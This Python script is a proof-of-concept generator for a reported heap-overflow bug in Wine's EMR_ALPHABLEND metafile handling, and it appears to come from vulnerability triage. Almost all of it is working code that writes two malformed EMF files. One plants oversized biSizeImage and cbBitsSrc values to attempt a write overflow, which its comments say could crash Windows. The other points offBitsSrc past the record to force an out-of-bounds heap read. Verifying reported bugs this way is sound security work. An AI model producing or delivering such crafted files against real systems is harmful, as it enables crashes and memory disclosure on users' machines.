#!/usr/bin/env python3
"""
PoC generator for the EMR_ALPHABLEND heap-overflow report.

Report claims (enhmetafile.c:1997-2002):
  hBmp = CreateDIBSection(hdc, pbi, ...)      -- allocates 'bits' from geometry
  GetObjectW(hBmp, sizeof(dib), &dib);
  copy_size = min(dib.dsBmih.biSizeImage,     -- if Wine returns attacker biSizeImage ...
                  pAlphaBlend->cbBitsSrc);
  memcpy(bits, mr + offBitsSrc, copy_size);   -- ... this overflows 'bits'

Generates two EMF files that stress-test the code path:

  poc_write_overflow.emf
      1x1 32-bpp bitmap  →  bits buffer = 4 bytes (from geometry)
      biSizeImage = 0x7fffffff  (attacker value; Wine's bitmapinfo_from_user_bitmapinfo
                                 overwrites it with the geometry-derived value for BI_RGB,
                                 so Wine is NOT vulnerable to the write overflow)
      cbBitsSrc   = 0x7fffffff  (attacker value)
      Expected:   copy_size = min(4, 0x7fffffff) = 4  →  safe copy, no crash
      On Windows (if GetObjectW returns raw biSizeImage):
                  copy_size = min(0x7fffffff, 0x7fffffff) = 0x7fffffff  →  CRASH

  poc_oob_read.emf
      1x1 32-bpp bitmap, valid biSizeImage=4 from geometry
      offBitsSrc = 0xffff  (far past the 164-byte record)
      cbBitsSrc  = 4
      Expected:   copy_size = 4, then memcpy reads 4 bytes at mr+0xffff
                  →  heap OOB read (no bounds check on offBitsSrc vs nSize)
"""

import struct, sys

# ── EMF record type constants ──────────────────────────────────────────────────
EMR_HEADER     = 1
EMR_EOF        = 14
EMR_ALPHABLEND = 114

ENHMETA_SIGNATURE = 0x464D4520


def pack_enhmetaheader(total_bytes, nrecords):
    """ENHMETAHEADER – 88 bytes (basic form, no pixel-format extension)."""
    return struct.pack(
        "<II"       # iType, nSize
        "iiii"      # rclBounds  (left, top, right, bottom)
        "iiii"      # rclFrame   (in 0.01 mm units)
        "II"        # dSignature, nVersion
        "II"        # nBytes, nRecords
        "HH"        # nHandles, sReserved
        "II"        # nDescription, offDescription
        "I"         # nPalEntries
        "ll"        # szlDevice   (pixels)
        "ll",       # szlMillimeters
        EMR_HEADER, 88,
        0, 0, 10, 10,
        0, 0, 2540, 2540,
        ENHMETA_SIGNATURE, 0x00010000,
        total_bytes, nrecords,
        1, 0,
        0, 0,
        0,
        1024, 768,
        270, 202,
    )


def pack_emr_eof():
    """EMR_EOF – 20 bytes."""
    nSize = 20
    return struct.pack("<IIIII",
        EMR_EOF, nSize,
        0,      # nPalEntries
        nSize,  # offPalEntries (points just past itself)
        nSize,  # nSizeLast
    )


def pack_bitmapinfoheader(width, height, bpp, size_image_override=None):
    """BITMAPINFOHEADER – 40 bytes.  size_image_override lets us plant a bad value."""
    actual_stride = ((width * bpp + 31) // 32) * 4
    actual_size   = actual_stride * abs(height)
    si = size_image_override if size_image_override is not None else actual_size
    return struct.pack("<IiiHHIIiiII",
        40,          # biSize
        width,       # biWidth
        height,      # biHeight
        1,           # biPlanes
        bpp,         # biBitCount
        0,           # biCompression  BI_RGB
        si,          # biSizeImage
        0, 0,        # biXPelsPerMeter, biYPelsPerMeter
        0, 0,        # biClrUsed, biClrImportant
    ), actual_size


def pack_emralphablend(bmi_bytes, bits_bytes, cb_bits_src_override=None,
                       off_bits_src_override=None):
    """
    EMRALPHABLEND record.

    Layout (offsets relative to record start):
      [  0..107] EMRALPHABLEND fixed header  (108 bytes)
      [108..147] BITMAPINFOHEADER            ( 40 bytes)
      [148..163] pixel data                  ( 16 bytes)
    """
    off_bmi  = 108
    cb_bmi   = len(bmi_bytes)
    off_bits = 108 + cb_bmi   # 148 for a plain BITMAPINFOHEADER
    cb_bits  = cb_bits_src_override if cb_bits_src_override is not None else len(bits_bytes)

    if off_bits_src_override is not None:
        off_bits_used = off_bits_src_override
    else:
        off_bits_used = off_bits

    total_size = 108 + cb_bmi + len(bits_bytes)

    # Identity XFORM (six little-endian floats)
    xform_id = struct.pack("<ffffff", 1.0, 0.0, 0.0, 1.0, 0.0, 0.0)

    # BLENDFUNCTION packed as DWORD:
    #   BlendOp=AC_SRC_OVER(0), BlendFlags=0, SourceConstantAlpha=255, AlphaFormat=0
    dw_rop = struct.pack("<BBBB", 0, 0, 255, 0)

    hdr  = struct.pack("<II", EMR_ALPHABLEND, total_size)   # emr       8
    hdr += struct.pack("<iiii", 0, 0, 10, 10)               # rclBounds 16
    hdr += struct.pack("<iiii", 0, 0, 10, 10)               # x/y/cx/cyDest 16
    hdr += dw_rop                                            # dwRop      4
    hdr += struct.pack("<ii", 0, 0)                         # xSrc,ySrc  8
    hdr += xform_id                                          # xformSrc  24
    hdr += struct.pack("<II", 0, 0)                         # crBkColor,iUsage  8
    hdr += struct.pack("<IIII",                              # bmi/bits offsets/sizes 16
                       off_bmi, cb_bmi, off_bits_used, cb_bits)
    hdr += struct.pack("<ii", 1, 1)                          # cxSrc,cySrc  8

    assert len(hdr) == 108, f"Fixed header {len(hdr)} != 108"

    return hdr + bmi_bytes + bits_bytes


def build_emf(alphablend_record):
    header_bytes  = pack_enhmetaheader(0, 0)   # placeholders
    eof_bytes     = pack_emr_eof()
    total         = len(header_bytes) + len(alphablend_record) + len(eof_bytes)
    nrecords      = 3

    header_bytes = pack_enhmetaheader(total, nrecords)
    return header_bytes + alphablend_record + eof_bytes


# ── PoC 1: write-overflow attempt (biSizeImage + cbBitsSrc both 0x7fffffff) ───

bmi1, actual1 = pack_bitmapinfoheader(1, 1, 32, size_image_override=0x7fffffff)
bits1 = b"\xDE\xAD\xBE\xEF" * 4          # 16 bytes actually in the record

rec1  = pack_emralphablend(bmi1, bits1, cb_bits_src_override=0x7fffffff)
emf1  = build_emf(rec1)

with open("poc_write_overflow.emf", "wb") as f:
    f.write(emf1)

print("poc_write_overflow.emf written  ({} bytes)".format(len(emf1)))
print("  Geometry:    1x1 32-bpp  →  actual bits buffer = {} byte(s)".format(actual1))
print("  biSizeImage: 0x7fffffff  (attacker value planted in BITMAPINFOHEADER)")
print("  cbBitsSrc:   0x7fffffff  (attacker value in EMRALPHABLEND)")
print("  Wine path:   bitmapinfo_from_user_bitmapinfo() rewrites biSizeImage = {}".format(actual1))
print("               copy_size = min({}, 0x7fffffff) = {}  → no write overflow".format(actual1, actual1))
print("  Windows:     if GetObjectW returns raw biSizeImage, copy_size = 0x7fffffff → CRASH")
print()

# ── PoC 2: OOB read (offBitsSrc past end of 164-byte record) ──────────────────

bmi2, actual2 = pack_bitmapinfoheader(1, 1, 32)
bits2 = b"\xCC" * 16

rec2 = pack_emralphablend(bmi2, bits2, off_bits_src_override=0xffff)
emf2 = build_emf(rec2)

with open("poc_oob_read.emf", "wb") as f:
    f.write(emf2)

print("poc_oob_read.emf written  ({} bytes)".format(len(emf2)))
print("  Record size: {} bytes".format(len(rec2)))
print("  offBitsSrc:  0xffff  (past end of record)".format())
print("  copy_size:   {} bytes (biSizeImage from geometry)".format(actual2))
print("  Effect:      memcpy reads {} byte(s) from mr+0xffff → heap OOB read".format(actual2))
print("  No bounds check on offBitsSrc in enhmetafile.c:2002")
